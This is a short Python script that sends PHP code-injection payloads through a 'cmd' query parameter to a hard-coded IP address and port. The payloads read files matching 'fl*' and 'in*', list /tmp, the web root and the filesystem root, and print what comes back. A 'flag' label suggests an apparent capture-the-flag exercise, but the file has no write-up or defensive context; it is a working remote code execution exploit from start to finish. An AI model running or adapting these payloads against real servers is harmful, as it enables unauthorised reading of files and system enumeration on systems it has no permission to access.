import urllib.request, urllib.parse, hashlib
T="http://211.103.180.146:34520/"
def run(v,label):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        b=urllib.request.urlopen(url, timeout=25).read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return b""
    tail=b.split(b"?>")[-1]
    print(f"[{label}] bytes={len(tail)} OUT> "+tail[:300].decode('utf-8','replace').replace("\r\n"," | ")[:300])
    return tail

run("var_dump(file_get_contents(glob('fl*')[0]))?>x","var_dump fl*")
run("var_dump(filesize(glob('fl*')[0]))?>x","filesize fl*")
run("var_dump(file_get_contents(glob('in*')[0]))?>x","var_dump in*")
run("var_dump(filesize(glob('in*')[0]))?>x","filesize in*")
run("var_dump(glob('/tmp/*'))?>x","var_dump glob tmp")
run("print(implode(',',scandir('/var/www/html')))?>x","scandir docroot")
run("print(implode(',',scandir('/')))?>x","scandir /")
t=run("var_dump(file_get_contents(glob('/tmp/*')[0]))?>x","recheck /tmp/flag")
